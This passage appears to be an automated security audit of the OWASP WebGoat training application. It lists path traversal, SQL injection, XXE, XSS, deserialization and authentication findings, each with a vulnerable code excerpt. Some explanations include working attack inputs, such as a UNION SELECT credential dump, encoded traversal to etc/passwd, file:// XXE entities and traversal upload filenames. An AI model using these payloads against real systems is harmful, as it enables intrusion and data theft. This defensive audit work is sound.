- **Explanation**: The `fullName` value is used directly to construct a file path under `uploadDirectory` without sanitization or canonical-path validation. An attacker can supply a malicious `fullName` containing path traversal sequences such as `../../` or an absolute path, causing `new File(uploadDirectory, fullName)` to resolve outside the intended upload directory. The uploaded file bytes are then written to that resolved location, allowing arbitrary file creation or overwrite. Depending on the server environment, this can lead to remote code execution, persistence, or full system compromise.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



### [HIGH] Path Traversal via Incomplete `../` Filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The code attempts to prevent path traversal by removing only the literal sequence `../`. This blacklist-based sanitization is incomplete and can be bypassed. For example, an attacker can supply a value such as `....//`, which becomes `../` after the replacement, or use alternate traversal sequences such as `..\..\` on Windows. If the resulting `fullName` is used to construct the destination path in `super.execute(...)`, an attacker can write the uploaded file outside the intended profile directory, potentially overwriting application files or achieving remote code execution.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



### [HIGH] Path Traversal via URL-Encoded Query Parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```
      var queryParams = request.getQueryString();
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The code validates the raw query string for literal `..` and `/`, but `request.getParameter("id")` returns the URL-decoded value. An attacker can bypass the check by encoding traversal sequences, for example `id=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`. The decoded value contains `../`, so the constructed `File` escapes the intended `catPicturesDirectory`. If the target file exists, its contents are returned; if it does not exist, the response returns a directory listing of the resolved parent directory via `catPicture.getParentFile().listFiles()`. This allows arbitrary directory listing and disclosure of files ending in `.jpg`, including the lesson secret file and potentially sensitive image files outside the intended directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



### [CRITICAL] Zip Slip path traversal via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The code extracts each ZIP entry to `new File(tmpZipDirectory.toFile(), e.getName())` without validating or canonicalizing `e.getName()`. A malicious ZIP can contain entry names with `../` sequences or absolute paths, allowing the extraction path to escape the temporary directory. The `.zip` filename check only applies to the uploaded file name, not to the entry names inside the archive. Because `Files.copy(..., REPLACE_EXISTING)` is used, an attacker can write or overwrite files outside the intended upload directory, potentially corrupting application data, replacing profile images, overwriting configuration or executable files, and leading to remote code execution or privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



### [HIGH] Authentication Bypass via Unsigned Spoofed Cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-565
- **Evidence**:
```
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
      return failed(this)
          .feedback("spoofcookie.cookie-login")
          .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
          .build();
    }

    return failed(this).feedback("spoofcookie.wrong-cookie").build();
  }
```
- **Explanation**: The login endpoint uses the client-supplied `spoof_auth` cookie as a credential when present and delegates authentication entirely to `cookieLoginFlow`. The cookie contains only an encoded username and is not bound to a server-side session, password, or cryptographic integrity check. An attacker can set the `spoof_auth` cookie to an encoding of `tom` and submit a request to `/SpoofCookie/login`; the server decodes the cookie, sees the known username, and returns success without validating a password. This allows unauthorized access as `tom` and demonstrates a broader authentication flaw: any cookie that can be forged or replayed can authenticate a user.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



### [HIGH] Insecure cookie encoding with no integrity verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-565
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The class uses only reversible, non-cryptographic transformations (lowercasing, appending a random alphabetic salt, reversing, hex encoding, and Base64 encoding) to protect cookie values. This provides no real confidentiality or integrity. The `decode` method also never verifies that the removed suffix equals the expected `SALT`; it simply discards the last `SALT.length()` characters. An attacker can therefore craft a Base64/hex string that decodes to an arbitrary value plus any 10 characters, causing the application to accept a forged cookie value. If this encoder is used for session, authentication, or authorization cookies, an attacker can spoof user identity or escalate privileges.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



### [CRITICAL] SQL Injection via Unsanitized User Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
  public AttackResult injectableQuery(String accountName) {
    String query = "";
    try (Connection connection = dataSource.getConnection()) {
      boolean usedUnion = this.unionQueryChecker(accountName);
      query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

      return executeSqlInjection(connection, query, usedUnion);
    } catch (Exception e) {
      return failed(this)
          .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
          .build();
    }
  }
```
- **Explanation**: The `userid_6a` request parameter is passed to `injectableQuery` and concatenated directly into the SQL string without parameterization or sanitization. The resulting query is later executed by `statement.executeQuery(query)`. An attacker can inject arbitrary SQL, for example `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --`, to read sensitive database contents such as usernames and passwords. The returned error and query output also aid exploitation by revealing SQL syntax and database errors.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



### [CRITICAL] SQL Injection via concatenated query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The attacker-controlled `action_string` request parameter is concatenated directly into a SQL `LIKE` clause and executed with `Statement.executeQuery`. An attacker can break out of the quoted string and inject arbitrary SQL, enabling data exfiltration, authentication/authorization bypass, data modification, or database-specific attacks such as stacked queries or denial of service.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



### [CRITICAL] SQL Injection via concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
    String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
    try (Connection connection = dataSource.getConnection()) {
      PreparedStatement query =
          connection.prepareStatement(
              queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL query string before it is passed to `PreparedStatement`. Although `login_count` is safely bound with `query.setInt(1, count)`, `accountName` is not parameterized. An attacker can supply a crafted `userid` value such as `1 OR 1=1` or a `UNION SELECT` payload to alter the SQL query semantics, bypass the intended filter, and read arbitrary rows from `user_data` or potentially other database data accessible to the application.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



### [CRITICAL] SQL Injection via User-Supplied Query Parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed with `Statement.executeQuery(query)` on line 62. An attacker can supply SQL syntax (for example, quote-based payloads, boolean conditions, or `UNION SELECT` payloads) to bypass the intended `WHERE` clause, retrieve arbitrary database rows, or potentially perform further SQL manipulation if the driver/database configuration allows it. This exposes confidential employee data and compromises the database layer.

### [HIGH] Cross-Site Scripting in Generated HTML Table
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
          table.append("</tr>");
        }
```
- **Explanation**: Values retrieved from the `ResultSet` are appended directly into HTML without HTML encoding. Combined with the SQL injection above, an attacker can force the query to return attacker-controlled strings, for example via a crafted `UNION SELECT` payload, and have those strings rendered as HTML or JavaScript in the browser. This can lead to reflected XSS, session theft, malicious UI actions, or further client-side compromise. Column names are also inserted unescaped into `<th>` elements on line 110.

### [LOW] Sensitive Information Disclosure via Exception Messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }
```
- **Explanation**: Raw `SQLException` messages are returned to the client. These messages can disclose database version, schema details, table or column names, or fragments of the executed SQL query, which assists SQL injection exploitation. The message is also inserted into HTML without escaping, which may additionally become an XSS vector if the exception message contains attacker-controlled data.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
    try (Connection connection = dataSource.getConnection()) {
      // V2019_09_26_7__employees.sql
      int oldMaxSalary = this.getMaxSalary(connection);
      int oldSumSalariesOfOtherEmployees = this.getSumSalariesOfOtherEmployees(connection);
      // begin transaction
      connection.setAutoCommit(false);
      // do injectable query
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      SqlInjectionLesson8.log(connection, queryInjection);
      statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` are concatenated directly into a SQL string and passed to `Statement.execute()` without parameterization or safe escaping. An attacker can close the string literals and inject arbitrary SQL syntax, e.g. `' OR '1'='1` or database-specific stacked statements, to read or modify employee data, bypass intended integrity checks, or execute other SQL operations with the application's database privileges.

### [LOW] Information Exposure Through Error Message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-209
- **Evidence**:
```
    } catch (SQLException e) {
      return failed(this)
          .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
          .build();
    }
```
- **Explanation**: The raw `SQLException` message is returned to the client in the response output. By triggering SQL errors, for example through malformed injected SQL, an attacker can obtain database error details such as DBMS type/version, SQL syntax, schema/table/column names, or query fragments, which materially assists further SQL injection and reconnaissance attacks.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



### [CRITICAL] Unsafe XStream Deserialization
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
    @PostMapping("/VulnerableComponents/attack1")
    public @ResponseBody AttackResult completed(@RequestParam String payload) {
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      Contact contact = null;

      try {
        if (!StringUtils.isEmpty(payload)) {
          payload =
              payload
                  .replace("+", "")
                  .replace("\r", "")
                  .replace("\n", "")
                  .replace("> ", ">")
                  .replace(" <", "<");
        }
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The application deserializes attacker-controlled XML using `XStream.fromXML()` without configuring an allowlist or security framework. XStream can instantiate arbitrary classes and invoke constructors, setters, or other methods during deserialization, allowing an attacker to build gadget chains that may lead to remote code execution, arbitrary file access, or server compromise. The string replacements are not a secure mitigation and do not prevent malicious XML payloads.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string without contextual encoding or sanitization, and the resulting string is returned in the `output` field of the response. An attacker can supply malicious HTML/JavaScript in `field1` and have it rendered in the victim's browser, enabling reflected XSS attacks such as session theft, phishing, or actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint parses attacker-controlled request body as XML using `comments.parseXml(commentStr, false)`, where the `false` flag indicates an insecure parser configuration. This allows XML DOCTYPE/entity declarations to be processed. An attacker can submit XML containing external entities or parameter entities, including blind XXE payloads that reference local files or external URLs. This can disclose the contents of `secret.txt` or other files readable by the application, and may also trigger server-side requests to attacker-controlled infrastructure (SSRF).

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



### [HIGH] XML External Entity (XXE) via insecure XMLInputFactory configuration
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: `parseXml()` processes attacker-controlled XML with `XMLInputFactory` and JAXB. When `securityEnabled` is false, no external entity/DTD protections are configured, allowing an attacker to submit XML containing a `DOCTYPE` with external entities (for example `SYSTEM "file:///etc/passwd"` or an external HTTP URL). The unmarshaller resolves the entity, and the resulting content can be reflected back to the attacker or used to make internal network requests. This can lead to local file disclosure, SSRF, and potentially denial of service via entity expansion.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



### [CRITICAL] XML External Entity (XXE) via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
    if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
      try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML when the `Content-Type` header contains `application/xml` and passes it to `comments.parseXml(commentStr, false)`. The `false` argument disables secure XML processing, allowing the XML parser to process DOCTYPE declarations and external entities. An attacker can submit a malicious XML payload such as a `SYSTEM` or `file://` external entity to read arbitrary files from the server, or use external entities to perform server-side request forgery (SSRF) against internal services.

### [LOW] Information exposure through stack trace in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: When XML parsing fails, the full Java stack trace is returned to the client in the assignment output. An attacker can deliberately submit malformed XML to trigger this path and receive internal implementation details, such as class names, library versions, file paths, and parser behavior. This information can be used to fingerprint the application stack and refine further attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



### [CRITICAL] XML External Entity Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
  @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts arbitrary request body content and passes it directly to `CommentsCache.parseXml(..., false)`. The `false` flag selects the non-hardened XML parser, which allows DOCTYPE declarations and external entity processing. An attacker can submit XML containing external entities, such as a `file:` entity, to read sensitive local files, or an HTTP entity to trigger SSRF. The lesson’s `checkSolution` method confirms exploitation by checking whether the parsed comment text contains known filesystem paths, demonstrating that external entity expansion can leak file contents.

### [LOW] Information Exposure Through Exception Stack Trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
    } catch (Exception e) {
      error = ExceptionUtils.getStackTrace(e);
    }
    return failed(this).output(error).build();
```
- **Explanation**: When XML parsing fails, the full Java stack trace is returned to the client in the `output` field of the `AttackResult`. This can disclose internal class names, package structure, dependency versions, file paths, and other implementation details that assist attackers in fingerprinting the application and crafting follow-up attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



### [CRITICAL] Path traversal in uploaded file name
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: The uploaded file’s original filename is used directly in `Path.resolve()` without sanitizing or validating it against the intended upload directory. A multipart request can include a filename such as `../../../../tmp/evil.jsp`, `../config/app.properties`, or an absolute path like `/etc/cron.d/evil`. Java’s `Path.resolve()` will resolve relative `..` segments and absolute paths, allowing the upload to escape the per-user directory under `fileLocation`. Because the code also calls `Files.deleteIfExists()` before copying, an attacker can delete or overwrite existing files. Depending on the permissions of the application process and whether writable web/application directories are reachable, this can lead to arbitrary file write, configuration tampering, or remote code execution.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



### [HIGH] Insecure Password Storage Using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application configures `NoOpPasswordEncoder`, which means passwords are neither hashed nor encoded. Passwords must therefore be stored in plaintext or compared as plaintext. If the user database is exposed, all user credentials are immediately disclosed, and password reuse can compromise other systems.

### [MEDIUM] Cross-Site Request Forgery Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is globally disabled while the application uses cookie-based session authentication via form login and OAuth2 login. An attacker can trick an authenticated victim into submitting forged state-changing requests, potentially performing actions on behalf of the victim without their consent.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



### [HIGH] Missing password hashing before persistence
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```
userRepository.save(new WebWolfUser(username, password));
```
- **Explanation**: The `addUser` method persists the supplied password directly through the `WebWolfUser` constructor without applying a Spring Security `PasswordEncoder` or another secure password hash (such as BCrypt, scrypt, or Argon2). If the repository stores the password as provided, credentials are kept in a recoverable form, exposing them to attackers who gain database access, backups, or logs, and enabling credential reuse and account takeover.

## src/main/resources/application-webgoat.properties



### [MEDIUM] Stack traces exposed in HTTP error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `spring.web.error.include-stacktrace=always` causes Spring Boot to include Java stack traces in HTTP error responses. An attacker can trigger application errors and obtain stack traces that may reveal internal package names, class names, library versions, file paths, and potentially sensitive application logic or configuration details, aiding further attacks.

### [HIGH] Spring Boot Actuator endpoints expose environment and configuration data
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The configuration exposes Spring Boot Actuator endpoints over HTTP, including `/actuator/env`, `/actuator/configprops`, and detailed health information. If these endpoints are reachable without authentication or authorization, an attacker can retrieve application configuration, infrastructure details, database information, and potentially sensitive environment values. This can facilitate targeted attacks such as credential theft, dependency fingerprinting, or further exploitation.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The SSL keystore password defaults to the hardcoded value `password` when `WEBGOAT_KEYSTORE_PASSWORD` is not provided. If SSL is enabled and the keystore file is accessible, an attacker can use the known password to open the keystore, extract the private key, and potentially decrypt TLS traffic or impersonate the service.

## src/main/resources/lessons/jwt/js/jwt-refresh.js



### [HIGH] Hard-coded Credentials in Client-Side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user `Jerry` is embedded in client-side JavaScript and is therefore visible to anyone who loads the application or inspects the network response. An attacker can read the delivered script, extract the password, and submit a login request to `JWT/refresh/login` to obtain valid access and refresh tokens for that user, resulting in unauthorized access to the application or API.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js



### [HIGH] DOM-based cross-site scripting via unsanitized server output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
              renderOutput: function (output) {
                  var s = this.removeSlashesFromJSON(output);
                  this.$curOutput.html(polyglot.t(s) || "");
                  this.$curOutput.show(400)
              },
```
- **Explanation**: The AJAX response field `data.output` is passed through `removeSlashesFromJSON()` and then inserted into the DOM with jQuery `.html()`, which parses the string as HTML. If the server reflects attacker-controlled assignment input, error data, or other user-influenced content in `output`, the attacker can inject `<script>` or event-handler HTML and execute JavaScript in the victim’s browser, enabling session theft, CSRF-token theft, DOM manipulation, or account takeover.

### [HIGH] DOM-based cross-site scripting via unsanitized feedback/error response
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
              renderFeedback: function (feedback) {
                  var s = this.removeSlashesFromJSON(feedback);
                  this.$curFeedback.html(polyglot.t(s) || "");
                  this.$curFeedback.show(400)

              },
```
- **Explanation**: `onSuccessResponse()` calls `renderFeedback(data.feedback)`, and `onErrorResponse()` calls `renderFeedback(data.responseText)` for HTTP 403 responses. The feedback string is inserted with `.html()` after only removing backslash escapes, without HTML encoding or sanitization. If an attacker can influence the server feedback or the 403 response body, they can inject HTML/JavaScript and execute it in the victim’s browser.
